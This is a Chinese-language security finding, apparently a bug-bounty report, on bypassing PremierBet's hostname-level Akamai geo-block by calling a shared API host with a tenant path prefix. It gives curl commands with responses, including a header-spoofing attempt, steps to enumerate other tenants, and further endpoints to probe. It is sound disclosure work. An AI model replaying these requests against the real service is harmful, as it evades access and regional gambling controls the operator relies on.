# PremierBet 多租户地域封锁绕过（专用主机 403 → 共享主机 /<tenant>/ 前缀 200）

## 结论
地域/ACL 门禁加在**主机名层**（Akamai 属性 Africa_Shared），业务隔离加在**URL 路径层**（`/{tenant}/v3/...`）。
共享主机上的租户前缀路由既不做出口地域校验、也不要求鉴权，因此专用租户主机的封锁可被完全跳过。

```
  [非目标国出口]
        │
        ├─ GET https://tg.<domain>/                      → 403 (Akamai Africa_Shared)   ✗ 被封锁
        ├─ GET https://sportsapi-tg.<domain>/           → 500 (后端不可用/ACL)          ✗
        └─ GET https://sports-api.<domain>/tg/v3/...    → 200 (真实租户业务数据)         ✓ 绕过
```

## 五条实测对照（2026-11-12 15:29–15:55 UTC，出口 41.10.80.24 ZA）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

### ① 专用主机：Akamai 按地域拒绝
curl -sk -D - -A "$UA" https://tg.<domain>/
# HTTP/2 403
# x-akamai-session-info: name=AKA_PM_PROPERTY_NAME; value=Africa_Shared
# <HTML><HEAD><TITLE>Access Denied</TITLE> ... errors.edgesuite.net
curl -sk -A "$UA" https://sportsapi-tg.<domain>/
# HTTP/2 500  Internal Server Error - Read
curl -sk -A "$UA" https://sportsapi-tg.<domain>/ -H 'X-Forwarded-For: 41.59.10.10' -H 'True-Client-IP: 41.59.10.10'
# 仍 403 —— 伪造 IP 头对该 Akamai 属性无效

### ② 共享主机 + 租户前缀：赛事量
curl -sk -A "$UA" "https://sports-api.<domain>/tg/v3/sports/events-count?country=TG&group=g8&locale=fr&eventState=PRE_MATCH"
# HTTP/2 200, 1171 bytes
# {"eventsCountPerSport":[{"sportId":"football","eventCount":1301}, ...]}

### ③ 法语本地化赛事目录
curl -sk -A "$UA" "https://sports-api.<domain>/tg/v3/public/competitions?country=TG&group=g8&locale=fr&sportId=football&platform=desktop&clientId=web"
# HTTP/2 200, 27583 bytes
# {"categories":[{"id":"sr:category:322","name":"Afrique du Sud", ...}, ...]}

### ④ 游戏目录（证明非单点配置错）
curl -sk -A "$UA" "https://gaming-api.<domain>/tg/v3/casino/games/search?country=TG&group=g8&locale=fr&clientId=web&query=slot"
# HTTP/2 200, 164038 bytes
# {"data":{"games":[{"id":"49","displayName":"Navigator ", ...}, ...]}}

### ⑤ 租户绑定反证：排除"通用公共数据"
curl -sk "https://sports-api.<domain>/tg/v3/sports/events-count?country=NA&group=g8&locale=en&eventState=PRE_MATCH"
# HTTP/2 403
# {"status":403,"error":"NOT_SUPPORTED","violations":[{"field":"country","details":"NOT_SUPPORTED"}]}

curl -sk "https://sports-api.<domain>/tg/v3/sports/events-count?country=TG&group=g4&locale=fr&eventState=PRE_MATCH"
# HTTP/2 500  No endpoint GEt /tg/v3/...  ← 路由确为 TG 租户后端
```

## 租户参数从哪来
TG SPA bundle（`https://www.<domain>/tg/main.<hash>.esm.js`）里含：
```
siteId   = TG
group    = g8
currency = XOF
basePath = /tg/
apiBase  = https://sports-api.<domain>/tg/v3
```
改国家代号（ke/tz/ug/ng/gh/za/tg/cm/...）逐个试前缀即可枚举其它租户的匿名面。

## 判据汇总
| 观察 | 含义 |
|---|---|
| 专用主机 403 + `AKA_PM_PROPERTY_NAME` | 地域门禁确实存在 |
| 共享主机 `/{tenant}/v3/*` 200 + 真实业务 JSON | 门禁被绕过 |
| 换 country → 403 `NOT_SUPPORTED` | country 被强校验，不是装饰 |
| 换 group → 500 `No endpoint` | 前缀绑定具体租户后端 |
| 200 但返回 SPA HTML | 前缀不存在，网关回落前端 |

## 影响
非目标国读者可完整获取该租户赛事骨架、本地化赛事/游戏目录，可推断上架厂商与合规范围；无个人数据 → medium。
后续面：用 `public/competitions` 返回的 `sr:category:*` / 赛事 id 继续打赔率、盘口、bet-builder 接口。